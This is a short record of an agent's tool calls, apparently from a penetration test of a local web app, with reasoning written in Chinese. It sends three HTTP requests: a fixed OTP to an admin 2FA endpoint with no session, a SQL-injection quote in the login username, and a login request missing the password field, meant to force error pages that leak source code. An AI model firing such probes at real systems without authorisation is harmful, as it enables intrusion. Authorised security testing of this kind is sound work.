# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"若返回 success:true 且 Set-Cookie 则 2FA 无登录态校验","identifier":"post_2fa_no_session","params":{"form":{"code":"1234"},"headers":{"X-Requested-With":"XMLHttpRequest"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/admin/2fa"},"reason":"无会话直接提交固定 OTP 1234","tool_name":"do_http_request"},{"expectations":"引号导致 SQL 异常时泄露查询语句与源码行","identifier":"login_sqli_quote","params":{"form":{"password":"x","role":"employee","username":"emp'"},"headers":{"X-Requested-With":"XMLHttpRequest"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/login"},"reason":"用单引号触发 SQL 异常泄露源码","tool_name":"do_http_request"},{"expectations":"揭示 login 函数 param 顺序与后续代码行","identifier":"login_missing_password","params":{"form":{"username":"emp"},"headers":{"X-Requested-With":"XMLHttpRequest"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/login"},"reason":"缺字段触发 KeyError 泄露源码行","tool_name":"do_http_request"}],"identifier":"test_2fa_and_login_errors"}
```

